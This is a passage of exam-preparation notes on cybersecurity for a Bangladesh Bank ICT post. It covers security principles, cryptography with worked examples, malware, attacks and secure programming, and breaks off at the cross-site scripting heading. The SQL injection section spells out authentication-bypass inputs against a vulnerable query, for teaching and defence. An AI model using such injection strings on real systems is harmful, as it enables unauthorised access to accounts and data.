# 🔐 Cybersecurity, Secure Programming and Data Security: Detailed Notes for Bangladesh Bank AD (ICT)

> **Priority:** Rank **6 of 12** · 🔴 **P1** · about **5–6 of 70** Preliminary MCQs, plus cryptography, attack-and-defence and security-policy questions in the 150-mark written paper. A central bank always asks about security, and the 2016 heist is a favourite.\
> **Syllabus sub-topics:** CIA triad and security principles · Authentication and access control · Cryptography: symmetric, asymmetric, hashing, digital signatures, PKI, TLS · Malware and attacks · Secure programming: SQL injection, XSS, CSRF, buffer overflow, OWASP Top 10 · Network security: firewall, IDS/IPS, VPN · Data security: encryption, DLP, tokenisation, HSM · Security management and standards · Bangladesh context.\
> **Practice after reading:** `Preliminary/ICT/07 - Cybersecurity, Secure Programming and Data Security/Security_MCQ` · **Written model answers:** `Written/ICT/08 - Cyber Security and Cryptography/Security_Written`\
> **Priority key:** 🔴 P1 = must know, asked almost every year · 🟠 P2 = know well · 🟢 P3 = read once. **📝** marks a point that is often asked as an MCQ. All numerical crypto examples below were checked by computing them.

---

## 📑 Contents

1. 🔴 Security fundamentals
2. 🔴 Authentication and access control
3. 🔴 Cryptography basics and classical ciphers
4. 🔴 Symmetric-key cryptography
5. 🔴 Asymmetric-key cryptography
6. 🔴 Hashing, MAC, digital signatures, PKI and TLS
7. 🔴 Malware
8. 🔴 Attacks and social engineering
9. 🔴 Secure programming and web application security
10. 🟠 Network security
11. 🟠 Data security
12. 🟠 Security management, standards and incident response
13. 🔴 Bangladesh and banking context
14. ⚠️ Exam traps and quick revision

---

## 🔴 1. Security fundamentals

### 1.1 The CIA triad

| Goal | Meaning | Threat to it | Controls |
|---|---|---|---|
| **Confidentiality** | Only **authorised** people can **read** data | Eavesdropping, data leaks, shoulder surfing | **Encryption**, access control, data classification |
| **Integrity** | Data is **accurate** and not altered without authorisation | Tampering, MITM modification, unauthorised changes | **Hashing**, digital signatures, MACs, checksums, version control |
| **Availability** | Systems and data are **accessible when needed** | DoS/DDoS, hardware failure, ransomware, disasters | **Redundancy**, backups, DR sites, anti-DDoS, patching |

**Extended goals:**
- **Authentication:** verifying identity (who are you?).
- **Authorisation:** granting permissions (what may you do?).
- **Accountability / accounting:** tracing actions to a user (logs, audit trails).
- **Non-repudiation:** the sender **cannot deny** having sent a message (digital signatures).
- **Authenticity:** data comes from a genuine source.

📝 The opposite of CIA is **DAD**: **D**isclosure, **A**lteration, **D**estruction (denial).\
📝 **Parkerian hexad** adds **possession (control), authenticity and utility** to CIA.

### 1.2 Key terms

| Term | Meaning | Bank example |
|---|---|---|
| **Asset** | Anything of value | Customer database, SWIFT terminal |
| **Vulnerability** | A **weakness** that can be exploited | Unpatched server, weak password |
| **Threat** | A potential cause of harm (actor or event) | Hacker group, insider, flood |
| **Exploit** | Code or technique that uses a vulnerability | Malicious script for an unpatched bug |
| **Attack** | An actual attempt to cause harm | Phishing campaign against staff |
| **Risk** | Likelihood × impact of a threat exploiting a vulnerability | |
| **Control (countermeasure)** | Safeguard that reduces risk | Firewall, MFA, training |
| **Zero-day** | A vulnerability unknown to the vendor, with **no patch** available yet | |
| **Attack surface** | All points where an attacker can try to enter | Open ports, web forms, staff emails |

**Risk = Threat × Vulnerability × Impact** (qualitatively: risk = likelihood × impact).\
**Quantitative risk:** **ALE = SLE × ARO**, where SLE (Single Loss Expectancy) = asset value × exposure factor, ARO = Annual Rate of Occurrence.\
**Example:** server worth Tk 10 lakh, exposure factor 40% → SLE = Tk 4 lakh; expected twice a year (ARO = 2) → **ALE = Tk 8 lakh** per year. A control costing less than this per year is worth buying.

**Risk treatment options:** **avoid** (stop the activity), **mitigate/reduce** (add controls), **transfer** (insurance, outsourcing), **accept** (document and live with it).

### 1.3 Types of security controls

| By function | Purpose | Examples |
|---|---|---|
| **Preventive** | Stop an incident | Firewall, encryption, MFA, locks |
| **Detective** | Discover an incident | IDS, CCTV, audit logs, SIEM |
| **Corrective** | Fix after an incident | Restoring from backup, patching, antivirus quarantine |
| Deterrent | Discourage attackers | Warning banners, guards |
| Recovery | Restore operations | DR site, BCP |
| Compensating | Alternative when the main control is not possible | Extra monitoring for a legacy system |

| By type | Examples |
|---|---|
| **Administrative (managerial)** | Policies, training, background checks, separation of duties |
| **Technical (logical)** | Encryption, firewalls, access control lists, MFA |
| **Physical** | Guards, locks, biometric doors, CCTV, mantraps |

### 1.4 Security principles

- **Least privilege:** give users and programs **only the access they need**, no more.
- **Need to know:** access only to information required for the job.
- **Separation (segregation) of duties:** no single person controls a whole critical process. In banks: **maker-checker** (one person enters a transaction, another approves).
- **Defence in depth:** several **layers** of controls (firewall + IDS + endpoint protection + encryption + training), so one failure is not fatal.
- **Fail securely (fail-safe defaults):** when something fails, deny access by default.
- **Economy of mechanism:** keep designs simple. **Complete mediation:** check every access. **Open design:** security must not depend on keeping the design secret (**Kerckhoffs's principle**: only the key must be secret).
- **Job rotation and mandatory vacations:** expose fraud that needs continuous concealment.
- **Zero Trust:** "never trust, always verify": authenticate and authorise every request, even from inside the network.

---

## 🔴 2. Authentication and access control

### 2.1 Identification, authentication, authorisation, accounting

1. **Identification:** claiming an identity (user ID, account number).
2. **Authentication:** proving it (password, OTP, fingerprint).
3. **Authorisation:** deciding what the authenticated user may do.
4. **Accounting:** recording what the user did (logs).

**AAA protocols:** **RADIUS** (UDP; combines authentication and authorisation; encrypts only the password; common for network/Wi-Fi access) and **TACACS+** (Cisco, TCP 49; separates the three As; encrypts the whole payload; used for device administration).

### 2.2 Authentication factors

| Factor | Type | Examples |
|---|---|---|
| Something you **know** | Knowledge | Password, PIN, security question |
| Something you **have** | Possession | Bank card, OTP token, mobile phone, smart card |
| Something you **are** | Inherence (biometric) | Fingerprint, face, iris, voice |
| Somewhere you are | Location | GPS, IP address |
| Something you do | Behaviour | Typing rhythm, signature dynamics |

📝 **Multi-Factor Authentication (MFA)** needs factors from **two or more different categories**. Card + PIN at an ATM is **2FA** (have + know). **Password + security question is still single-factor** (both are "know").

**One-Time Passwords (OTP):**
- **HOTP:** HMAC-based, counter-driven (changes on each use).
- **TOTP:** time-based, changes every 30–60 seconds (Google Authenticator).
- SMS OTPs are vulnerable to **SIM swap** and interception; app-based or hardware tokens are stronger.

**Biometric accuracy:**
- **FAR (False Acceptance Rate, Type II error):** an impostor is accepted (security risk).
- **FRR (False Rejection Rate, Type I error):** a genuine user is rejected (inconvenience).
- **CER / EER (Crossover/Equal Error Rate):** the point where FAR = FRR. **Lower CER = more accurate system.**

**Password policy best practice:** long passphrases (12+ characters), no reuse, checked against breached-password lists, account lockout or rate limiting after failed attempts, MFA for privileged and remote access, stored only as salted slow hashes.\
**Key space:** 8 lowercase letters = 26⁸ ≈ 2.1 × 10¹¹ combinations; 8 characters from upper, lower and digits = 62⁸ ≈ 2.2 × 10¹⁴ (about 1,000 times more).

### 2.3 Single sign-on and identity protocols

- **SSO (Single Sign-On):** log in once and access many systems.
- **Kerberos:** ticket-based network authentication (MIT), used by Windows Active Directory. A **KDC** (Key Distribution Centre) has an **Authentication Server (AS)** and a **Ticket Granting Server (TGS)**; the user gets a **TGT** (ticket-granting ticket) and then service tickets. Uses **symmetric** keys and **timestamps** (clocks must be synchronised) and prevents replay attacks.
- **LDAP:** protocol for directory services (port 389; LDAPS 636).
- **SAML** (XML, enterprise web SSO), **OAuth 2.0** (delegated **authorisation**), **OpenID Connect** (authentication on top of OAuth) are covered in `10_Web_Notes`.
- **IAM** (Identity and Access Management) and **PAM** (Privileged Access Management: vaulting admin passwords, recording admin sessions) are key bank controls.

### 2.4 Access-control models

| Model | Who decides | How | Example |
|---|---|---|---|
| **DAC** (Discretionary) | The **owner** of the resource | Owner grants rights (ACLs) | Windows/Linux file permissions |
| **MAC** (Mandatory) | The **system**, by security **labels/clearances** | Users cannot change permissions | Military: Top Secret, Secret, Confidential |
| **RBAC** (Role-Based) | Permissions attached to **roles**; users get roles | | Teller, Officer, Manager in a core banking system |
| **ABAC** (Attribute-Based) | Policies on attributes of user, resource, environment | "Allow if department = Treasury and time 9–5 and device is managed" | Cloud IAM policies |
| Rule-based | Global rules | | Firewall rules |

**Formal models:**
- **Bell-LaPadula** (confidentiality): **no read up** (simple security property), **no write down** (★-property). Prevents leaking secrets downward.
- **Biba** (integrity): **no read down, no write up**. Prevents corrupting high-integrity data with low-integrity data.
- **Clark-Wilson** (integrity for commercial systems): well-formed transactions and separation of duties (fits banking).
- **Brewer-Nash (Chinese Wall):** prevents conflicts of interest (a consultant cannot access data of two competing clients).

---

## 🔴 3. Cryptography basics and classical ciphers

### 3.1 Terms

- **Plaintext** (readable message) → **encryption** with a **key** → **ciphertext** → **decryption** → plaintext.
- **Cipher:** the algorithm. **Key:** the secret value that controls it. **Key space:** number of possible keys (an n-bit key has 2ⁿ).
- **Cryptography** (making codes) + **cryptanalysis** (breaking them) = **cryptology**.
- **Steganography:** hiding the **existence** of a message (inside an image or audio file), unlike cryptography, which hides its **meaning**.
- **Kerckhoffs's principle:** a cryptosystem should be secure even if everything except the key is public.
- **Confusion** (hide the relationship between key and ciphertext: substitution) and **diffusion** (spread each plaintext bit over many ciphertext bits: permutation) are Shannon's two properties of a good cipher.

**Cryptanalysis attacks:** ciphertext-only · known-plaintext · chosen-plaintext · chosen-ciphertext · **brute force** (try every key) · frequency analysis (classical ciphers) · side-channel (timing, power use) · **birthday attack** (finding hash collisions in about 2^(n/2) tries).

### 3.2 Classical ciphers

| Cipher | Type | How it works |
|---|---|---|
| **Caesar** | Monoalphabetic substitution | Shift each letter by k (Caesar used 3): C = (P + k) mod 26 |
| Monoalphabetic substitution | Substitution | Any fixed letter-to-letter mapping (26! keys, but broken by **frequency analysis**) |
| **Vigenère** | **Polyalphabetic** substitution | Shift each letter by the matching letter of a repeated keyword |
| Playfair | Digraph substitution | Encrypts letter pairs with a 5 × 5 key square |
| Hill | Polygraphic substitution | Matrix multiplication mod 26 |
| **Rail fence, columnar** | **Transposition** | **Rearranges** the letters; letters themselves do not change |
| **One-time pad (Vernam)** | Substitution with XOR | Truly random key **as long as the message**, used **once** → **perfectly secure (unbreakable)**, but key distribution is impractical |

**Caesar example:** `BANK` with shift 3 → **`EDQN`**.

**Vigenère example:** plaintext `ATTACKATDAWN`, key `KEY` (K = 10, E = 4, Y = 24, repeated)\
A+K = K, T+E = X, T+Y = R, A+K = K, C+E = G, K+Y = I, … → ciphertext **`KXRKGIKXBKAL`**.

📝 **Substitution** replaces characters; **transposition** reorders them. Modern block ciphers use **both** in many rounds (product ciphers).

---

## 🔴 4. Symmetric-key cryptography

### 4.1 Concept

**Symmetric (secret-key, private-key, conventional) encryption** uses the **same key** to encrypt and decrypt. It is **fast** and used for **bulk data**. Main problem: **key distribution** (how to share the secret key safely) and the number of keys.

📝 **Keys needed** for n users to talk privately in pairs: symmetric = **n(n − 1)/2**; asymmetric = **2n** (one key pair each).\
n = 10 → symmetric **45** keys; asymmetric **20** keys. n = 100 → 4,950 vs 200.

### 4.2 Block vs stream ciphers

| Block cipher | Stream cipher |
|---|---|
| Encrypts **fixed-size blocks** (64 or 128 bits) | Encrypts **one bit or byte at a time** with a keystream (XOR) |
| DES, 3DES, **AES**, Blowfish, IDEA | **RC4** (broken), ChaCha20, A5/1 (GSM) |
| Needs a **mode of operation** and padding | Fast, low latency; good for real-time streams |

### 4.3 Important symmetric algorithms

| Algorithm | Block size | Key size | Rounds | Status |
|---|---|---|---|---|
| **DES** (1977, IBM/NBS) | 64 bits | **56 bits** (64 with parity) | **16** (Feistel network) | **Broken** by brute force (EFF "Deep Crack", 1998) |
| **3DES (TDEA)** | 64 bits | 112 or 168 bits (2 or 3 keys); Encrypt-Decrypt-Encrypt | 48 | Deprecated (slow, 64-bit block); still seen in old payment systems |
| **AES** (Rijndael; Daemen and Rijmen; NIST standard **2001**) | **128 bits** | **128 / 192 / 256 bits** | **10 / 12 / 14** | **Current standard**; substitution-permutation network (not Feistel) |
| Blowfish (Schneier) | 64 bits | 32–448 bits | 16 | Older; replaced by Twofish |
| Twofish | 128 bits | up to 256 bits | 16 | AES finalist |
| IDEA | 64 bits | 128 bits | 8.5 | Used in early PGP |
| RC4 | Stream | 40–2048 bits | – | **Broken**; banned in TLS |
| RC5 / RC6 | Variable | Variable | Variable | RC6 was an AES finalist |

📝 AES round count: **AES-128 → 10 rounds, AES-192 → 12, AES-256 → 14**. AES's block size is always 128 bits regardless of key size.\
📝 **Double DES** is not much stronger than DES because of the **meet-in-the-middle** attack, which is why **Triple** DES was used.\
DES brute-force key space = 2⁵⁶ ≈ **7.2 × 10¹⁶** keys.

### 4.4 Block-cipher modes of operation

| Mode | How it works | Notes |
|---|---|---|
| **ECB** (Electronic Codebook) | Each block encrypted **independently** | **Identical plaintext blocks → identical ciphertext blocks**; leaks patterns (the famous "ECB penguin" image). **Do not use** |
| **CBC** (Cipher Block Chaining) | Each plaintext block XORed with the **previous ciphertext block** before encryption; first block uses a random **IV** | Widely used; sequential encryption; padding-oracle attacks if misused |
| CFB / OFB | Turn a block cipher into a stream cipher | |
| **CTR** (Counter) | Encrypt a counter and XOR with the plaintext | Parallelisable; no padding |
| **GCM** (Galois/Counter Mode) | CTR + authentication tag | **Authenticated encryption (AEAD)**: confidentiality **and** integrity; used in TLS 1.3 |

---

## 🔴 5. Asymmetric-key cryptography

### 5.1 Concept

**Asymmetric (public-key) cryptography** (Diffie and Hellman, 1976) uses a **key pair**: a **public key** (shared with everyone) and a **private key** (kept secret). What one key encrypts, only the other can decrypt. It solves key distribution and enables **digital signatures**, but is **much slower** than symmetric encryption.

| Goal | Sender uses | Receiver uses |
|---|---|---|
| **Confidentiality** (only the receiver can read) | **Receiver's public key** to encrypt | **Receiver's private key** to decrypt |
| **Digital signature** (authentication + integrity + non-repudiation) | **Sender's private key** to sign | **Sender's public key** to verify |
| Both | Sign with own private key, then encrypt with receiver's public key | Decrypt with own private key, verify with sender's public key |

### 5.2 Symmetric vs asymmetric

| Basis | Symmetric | Asymmetric |
|---|---|---|
| Keys | One shared secret key | Public + private key pair |
| Speed | **Fast** (100–1,000× faster) | **Slow** |
| Key distribution | Difficult (secure channel needed) | Easy (public key can be published) |
| Keys for n users | n(n − 1)/2 | 2n |
| Key length for similar security | 128 bits (AES) | 3,072 bits (RSA) or 256 bits (ECC) |
| Provides | Confidentiality | Confidentiality, **key exchange, digital signatures, non-repudiation** |
| Use | Bulk data encryption | Key exchange, signatures, certificates |
| Examples | DES, 3DES, **AES**, Blowfish, RC4, ChaCha20 | **RSA**, **Diffie-Hellman**, **ECC**, DSA, ElGamal |

📝 **Hybrid encryption** (used by TLS, PGP): asymmetric cryptography exchanges a random **session key**, then fast **symmetric** encryption protects the data.

### 5.3 RSA (Rivest, Shamir, Adleman, 1977)

Security rests on the difficulty of **factoring** a large number n = p × q.

**Key generation:**
1. Choose two large primes p and q.
2. n = p × q.
3. φ(n) = (p − 1)(q − 1).
4. Choose e with 1 < e < φ(n) and gcd(e, φ(n)) = 1 (commonly 65,537).
5. Find d such that **d × e ≡ 1 (mod φ(n))**.
6. **Public key = (e, n); private key = (d, n).**

**Encrypt:** C = Mᵉ mod n · **Decrypt:** M = Cᵈ mod n

**Worked example:** p = 3, q = 11\
n = 33, φ(n) = 2 × 10 = 20\
e = 3 (gcd(3, 20) = 1) → d = 7, because 3 × 7 = 21 ≡ 1 (mod 20)\
Encrypt M = 4: C = 4³ mod 33 = 64 mod 33 = **31**\
Decrypt: 31⁷ mod 33 = **4** ✓

Practical RSA keys are **2,048 bits or more** (3,072 for long-term security).

### 5.4 Diffie-Hellman key exchange (1976)

Lets two parties agree on a **shared secret key over an insecure channel**. Security rests on the **discrete logarithm problem**. It does **not** encrypt messages or authenticate anyone by itself.

**Worked example:** public values p = 23 (prime), g = 5 (generator)\
Alice picks secret a = 6 → sends A = 5⁶ mod 23 = **8**\
Bob picks secret b = 15 → sends B = 5¹⁵ mod 23 = **19**\
Alice computes Bᵃ = 19⁶ mod 23 = **2**; Bob computes Aᵇ = 8¹⁵ mod 23 = **2** → shared key = **2**.

📝 Plain Diffie-Hellman is vulnerable to a **man-in-the-middle attack** because the public values are not authenticated; the fix is to sign them (authenticated DH, as in TLS). **Ephemeral** DH (DHE/ECDHE) gives **forward secrecy**: stealing the server's long-term key later does not reveal past session keys.

### 5.5 Other public-key algorithms

- **ECC (Elliptic Curve Cryptography):** same security as RSA with **much shorter keys** (256-bit ECC ≈ 3,072-bit RSA) → faster, less power; used in smart cards, mobile devices, TLS (ECDHE, ECDSA) and Bitcoin.
- **DSA / ECDSA:** digital signature algorithms (signing only, no encryption).
- **ElGamal:** based on discrete logarithms; encryption and signatures.
- **Post-quantum cryptography:** Shor's algorithm on a large quantum computer would break RSA, DH and ECC. NIST published its first post-quantum standards in **2024** (ML-KEM, from CRYSTALS-Kyber, for key exchange; ML-DSA, from CRYSTALS-Dilithium, for signatures). Banks are planning "crypto-agility" migrations.

---

## 🔴 6. Hashing, MAC, digital signatures, PKI and TLS

### 6.1 Cryptographic hash functions

A **hash function** maps input of any length to a **fixed-length** output (digest). It is **not encryption**: there is no key and it **cannot be reversed**.

**Properties:**
- **Deterministic:** the same input always gives the same hash.
- **Pre-image resistance (one-way):** given h, it is infeasible to find m with H(m) = h.
- **Second pre-image resistance:** given m₁, infeasible to find another m₂ with the same hash.
- **Collision resistance:** infeasible to find **any** two inputs with the same hash.
- **Avalanche effect:** changing one input bit changes about half the output bits.
- **Fast to compute**, fixed output size.

| Algorithm | Output size | Status |
|---|---|---|
| MD5 (Rivest, 1991) | **128 bits** | **Broken** (collisions); only for non-security checksums |
| SHA-1 (NSA/NIST, 1995) | **160 bits** | **Broken** (practical collision "SHAttered", 2017) |
| **SHA-256** (SHA-2 family) | **256 bits** | Secure; used in TLS certificates and **Bitcoin** |
| SHA-384 / SHA-512 (SHA-2) | 384 / 512 bits | Secure |
| **SHA-3** (Keccak, standard 2015) | 224–512 bits | Secure; different internal design (sponge) |
| RIPEMD-160 | 160 bits | Used in Bitcoin addresses |

📝 **Birthday paradox:** a collision in an n-bit hash can be found in about **2^(n/2)** attempts, so a 128-bit hash gives only 64-bit collision security.

**Uses of hashing:** password storage, file-integrity checks (downloads, forensics), digital signatures (sign the hash, not the whole document), blockchain, message authentication (HMAC), deduplication.

### 6.2 Password storage

- **Never store plaintext or reversibly encrypted passwords.** Store **salted hashes** made with a **slow** password-hashing function: **bcrypt, scrypt, Argon2** (winner of the 2015 Password Hashing Competition), PBKDF2.
- **Salt:** a random value unique to each user, stored with the hash. Identical passwords then have different hashes, and **precomputed rainbow tables become useless**.
- **Pepper:** a secret value added to all passwords, stored separately from the database (e.g. in an HSM).
- **Key stretching:** many iterations make each guess slow for an attacker.

### 6.3 MAC and HMAC

A **Message Authentication Code (MAC)** is a short tag computed from the message **and a shared secret key**. It proves **integrity and authenticity**. **HMAC** = hash-based MAC (e.g. HMAC-SHA256); CMAC uses a block cipher.\
📝 A MAC does **not** give **non-repudiation**, because both parties hold the same key (either could have created the tag). Only a **digital signature** gives non-repudiation.

### 6.4 Digital signatures

```
 SENDER                                          RECEIVER
 message --hash--> digest --encrypt with   ----> signature --decrypt with     --> digest 1
                             SENDER's PRIVATE key              SENDER's PUBLIC key
 message ---------------------------------------> message ----hash-----------> digest 2

 digest 1 == digest 2 ?  valid  :  tampered or forged
```

A **digital signature** provides **authentication** (who signed), **integrity** (not changed) and **non-repudiation** (the signer cannot deny it). It does **not** provide **confidentiality** (the message itself is not encrypted).

| Basis | Digital signature | Electronic signature | MAC |
|---|---|---|---|
| Based on | Asymmetric crypto + hash + certificate | Any electronic sign of intent (typed name, scanned image) | Symmetric key + hash |
| Integrity | ✅ | Not necessarily | ✅ |
| Non-repudiation | ✅ | Weak | ❌ |

In Bangladesh, digital signatures are legally valid under the **ICT Act 2006**, and Certifying Authorities are licensed by the **Controller of Certifying Authorities (CCA)**.

### 6.5 PKI and digital certificates

**PKI (Public Key Infrastructure):** the people, policies, hardware and software that create, manage, distribute, store and **revoke** digital certificates, so that a public key can be trusted to belong to its owner.

| Component | Role |
|---|---|
| **CA (Certificate Authority)** | Trusted third party that **issues and signs certificates** (DigiCert, GlobalSign; licensed CAs in Bangladesh) |
| **RA (Registration Authority)** | **Verifies the identity** of applicants for the CA |
| **Digital certificate (X.509)** | Binds a **public key** to an identity; signed by the CA |
| **CRL** (Certificate Revocation List) | List of revoked certificates published by the CA |
| **OCSP** (Online Certificate Status Protocol) | Real-time query of a certificate's status |
| Repository | Stores certificates and CRLs |
| Root CA / intermediate CA | Root (self-signed, kept offline) signs intermediates, which sign end-entity certificates → **chain of trust** |

**X.509 certificate fields:** version, **serial number**, signature algorithm, **issuer**, **validity period** (not before / not after), **subject**, **subject's public key**, extensions (key usage, subject alternative names), and the **CA's digital signature**.\
📝 A certificate contains the subject's **public** key, never the private key.

**Certificate validation levels:** DV (domain validated), OV (organisation validated), EV (extended validation).

### 6.6 SSL/TLS

**TLS (Transport Layer Security)** secures communication over TCP (HTTPS, secure email, VPNs). SSL (Netscape, 1990s) is obsolete; **SSL 2.0/3.0, TLS 1.0 and 1.1 are deprecated**; use **TLS 1.2 or 1.3** (TLS 1.3, 2018, has a faster 1-RTT handshake and only forward-secret, AEAD cipher suites).

**TLS 1.2 handshake (simplified):**
```
 Client                                                Server
   |--- ClientHello (TLS versions, cipher suites, random) ---->|
   |<-- ServerHello (chosen suite, random) + Certificate ------|
   |<-- (ServerKeyExchange for ECDHE) + ServerHelloDone -------|
   |  client verifies the certificate chain up to a trusted CA |
   |--- ClientKeyExchange (key share) + ChangeCipherSpec ----->|
   |--- Finished (encrypted) --------------------------------->|
   |<-- ChangeCipherSpec + Finished ---------------------------|
   |=========== application data, symmetric encryption ========|
```

**TLS provides:** confidentiality (symmetric encryption: AES-GCM, ChaCha20), integrity (MAC/AEAD), server authentication (certificate), optional **client authentication** (mutual TLS, used between banks and payment switches).

**Cipher suite** example: `TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256` = ECDHE key exchange, RSA authentication, AES-128-GCM encryption, SHA-256 for the handshake's hash.

**HSTS** (HTTP Strict Transport Security) tells browsers to use HTTPS only; **certificate pinning** makes an app accept only specific certificates (protects mobile banking apps from rogue CAs).

---

## 🔴 7. Malware

**Malware** (malicious software) is software designed to damage, disrupt or gain unauthorised access.

| Malware | Key characteristic |
|---|---|
| **Virus** | Attaches to a **host** file/program and spreads when the host runs; **needs user action** |
| **Worm** | **Self-replicates over networks** without a host or user action (Morris worm 1988, WannaCry 2017, Conficker) |
| **Trojan horse** | **Pretends to be legitimate** software but hides a malicious payload; does **not** self-replicate |
| **Ransomware** | **Encrypts** files (or threatens to leak them) and demands payment, usually in cryptocurrency (**WannaCry 2017**, NotPetya, LockBit). "Double extortion" = encrypt + threaten to publish |
| **Spyware** | Secretly collects user information |
| **Keylogger** | Records keystrokes (captures passwords, PINs) |
| **Adware** | Shows unwanted advertisements |
| **Rootkit** | Hides deep in the OS/kernel (or firmware) to conceal itself and keep privileged access; very hard to detect |
| **Bootkit** | Infects the boot sector/MBR, loads before the OS |
| **Backdoor** | Secret way in that **bypasses normal authentication** |
| **RAT** (Remote Access Trojan) | Gives an attacker remote control |
| **Bot / botnet** | Infected "zombie" computers controlled through a **C&C (command-and-control)** server; used for DDoS, spam, credential stuffing (Mirai botnet of IoT devices, 2016) |
| **Logic bomb** | Malicious code that runs when a **condition** is met (a date, an employee being removed from payroll) |
| Time bomb | Logic bomb triggered by a date/time |
| **Fileless malware** | Lives only in memory, using legitimate tools (PowerShell, WMI); leaves few files |
| Cryptojacker | Secretly uses the victim's CPU to mine cryptocurrency |
| Scareware | Fake security alerts that push the victim to pay or install malware |
| **Banking Trojan** | Steals online-banking credentials, often by injecting fake fields into bank web pages (Zeus, Dridex, TrickBot) |

**Virus types:** **file infector**, **boot sector virus**, **macro virus** (in Office documents), **polymorphic** (changes its code with each infection to evade signatures), **metamorphic** (rewrites itself completely), **stealth** (hides changes it made), multipartite (infects files and boot sector).

📝 **Virus vs worm vs Trojan:** a **virus needs a host and user action**; a **worm spreads by itself** over networks; a **Trojan** tricks the user into installing it and does not replicate.

**Defences:** antivirus/**EDR** (Endpoint Detection and Response), patching, application allow-listing, least privilege (no admin rights for users), email filtering, disabling Office macros, offline/immutable **backups** (key against ransomware), user awareness, network segmentation.

---

## 🔴 8. Attacks and social engineering

### 8.1 Social engineering

**Social engineering** manipulates **people** into giving information or access; it exploits trust, fear, urgency and helpfulness. It is the most common way attacks start.

| Attack | Description |
|---|---|
| **Phishing** | Mass fraudulent emails that imitate trusted sources to steal credentials or deliver malware |
| **Spear phishing** | Phishing **targeted** at a specific person or organisation, using personal details |
| **Whaling** | Spear phishing aimed at **senior executives** ("big fish") |
| **Vishing** | Voice phishing by **phone call** ("This is your bank; tell me the OTP") |
| **Smishing** | Phishing by **SMS** |
| **Pharming** | Redirects users to a fake website by **poisoning DNS** or editing the hosts file, even when they type the correct URL |
| **BEC** (Business Email Compromise) | Fake or hijacked executive/supplier email requesting urgent payments |
| **Pretexting** | Inventing a scenario (pretext) to get information |
| **Baiting** | Leaving infected USB drives for victims to plug in |
| **Tailgating / piggybacking** | Following an authorised person through a secure door |
| **Shoulder surfing** | Watching someone type a PIN or password |
| **Dumpster diving** | Searching rubbish for sensitive papers |
| Quid pro quo | Offering a service ("IT support") in exchange for information |
| Watering hole | Infecting a website the targets often visit |
| **Typosquatting** | Registering misspelled domains (`bangladesh-bnak.com`) |

**Defences:** **security awareness training** and phishing simulations, email authentication (SPF, DKIM, DMARC), MFA, verifying payment requests through a second channel, clean-desk policy.

### 8.2 Network attacks

| Attack | Description | Defence |
|---|---|---|
| **DoS** | Overwhelms a service so legitimate users cannot use it (attacks **availability**) | Rate limiting, firewalls |
| **DDoS** | DoS from **many sources** (a botnet) | Anti-DDoS/scrubbing services, CDNs |
| **SYN flood** | Many SYNs without completing the handshake; fills half-open connection table | SYN cookies |
| Ping flood / **Smurf** | ICMP floods; Smurf uses spoofed **broadcast** pings so many hosts reply to the victim | Block directed broadcasts |
| Ping of death | Oversized ICMP packet crashes old systems | Patching |
| Amplification (DNS, NTP) | Small spoofed requests produce large replies to the victim | Close open resolvers |
| **MITM** (man-in-the-middle) | Attacker secretly intercepts and possibly alters communication | TLS, certificate checks, VPN |
| **ARP spoofing/poisoning** | Fake ARP replies redirect LAN traffic to the attacker | Dynamic ARP Inspection, static ARP |
| **DNS spoofing / cache poisoning** | False DNS records send users to fake sites | **DNSSEC** |
| **IP spoofing** | Forged source IP address | Ingress/egress filtering |
| **MAC flooding** | Fills a switch's MAC table so it floods traffic like a hub | Port security |
| **Session hijacking** | Stealing a valid session ID/cookie to impersonate a user | HTTPS, HttpOnly/Secure cookies, session regeneration |
| **Replay attack** | Capturing valid data (e.g. an authentication message) and resending it | Timestamps, nonces, sequence numbers |
| **Packet sniffing** | Capturing traffic (Wireshark) to read unencrypted data | Encryption |
| Evil twin / rogue AP | Fake Wi-Fi access point with a trusted name | WPA2/3-Enterprise, user awareness |
| VLAN hopping | Reaching other VLANs by tagging tricks | Disable trunk negotiation, change the native VLAN |

### 8.3 Password attacks

| Attack | Description |
|---|---|
| **Brute force** | Try every possible combination |
| **Dictionary** | Try words from a list of common passwords |
| Hybrid | Dictionary words with variations (`Password123!`) |
| **Rainbow table** | Precomputed hash → password tables (**defeated by salting**) |
| **Credential stuffing** | Reuse username/password pairs leaked from other breaches |
| **Password spraying** | Try **one common password against many accounts** (avoids lockout) |
| Keylogging, shoulder surfing, phishing | Steal the password directly |
| Pass-the-hash | Reuse a stolen password hash to authenticate (Windows NTLM) |

### 8.4 Other attack terms

- **APT (Advanced Persistent Threat):** a skilled, often **state-sponsored** group that gains access and **stays hidden for a long time** to steal data or money (Lazarus Group).
- **Insider threat:** a current or former employee/contractor misusing access (malicious or careless).
- **Supply-chain attack:** compromising a trusted vendor's software or updates to reach its customers (SolarWinds, 2020).
- **Zero-day exploit:** attack on an unpatched, unknown vulnerability.
- **Privilege escalation:** gaining higher rights than granted (vertical: user → admin; horizontal: user → another user).
- **Watering hole, drive-by download:** infection simply by visiting a compromised site.
- **Cyber kill chain (Lockheed Martin):** reconnaissance → weaponisation → delivery → exploitation → installation → command and control → actions on objectives.
- **MITRE ATT&CK:** a knowledge base of real attacker tactics and techniques.
- **Hacker types:** **white hat** (ethical, authorised), **black hat** (malicious), **grey hat** (in between), script kiddie (uses others' tools), hacktivist (political motive), cyber-criminal, state-sponsored actor.

---

## 🔴 9. Secure programming and web application security

### 9.1 SQL injection (SQLi)

The attacker inserts SQL code into input fields so that it becomes part of the database query.

```sql
-- Vulnerable code builds the query by string concatenation:
query = "SELECT * FROM users WHERE username = '" + user + "' AND password = '" + pass + "'";

-- Attacker enters username:  admin' --
SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
-- "--" comments out the password check → logged in as admin without a password.

-- Or password:  ' OR '1'='1
SELECT * FROM users WHERE username = 'x' AND password = '' OR '1'='1'
-- The condition is always true → returns all users.
```

**Types:** in-band (**error-based**, **UNION-based**), **blind** (boolean-based, **time-based** using `SLEEP`), out-of-band. Impact: data theft, authentication bypass, data modification or deletion, sometimes server takeover.

**Defences:**
1. **Parameterised queries / prepared statements** (the primary fix): the query structure is fixed and input is treated only as data.
   ```java
   PreparedStatement ps = con.prepareStatement("SELECT * FROM users WHERE username = ? AND password_hash = ?");
   ps.setString(1, user);
   ps.setString(2, hash);
   ```
2. Stored procedures (without dynamic SQL inside), ORM frameworks.
3. **Input validation** with allow-lists (e.g. account number = digits only).
4. **Least-privilege database accounts** (the web app should not connect as DBA).
5. Generic error messages (no SQL errors shown to users), a **WAF** as an extra layer.

### 9.2 Cross-Site Scripting (XSS)

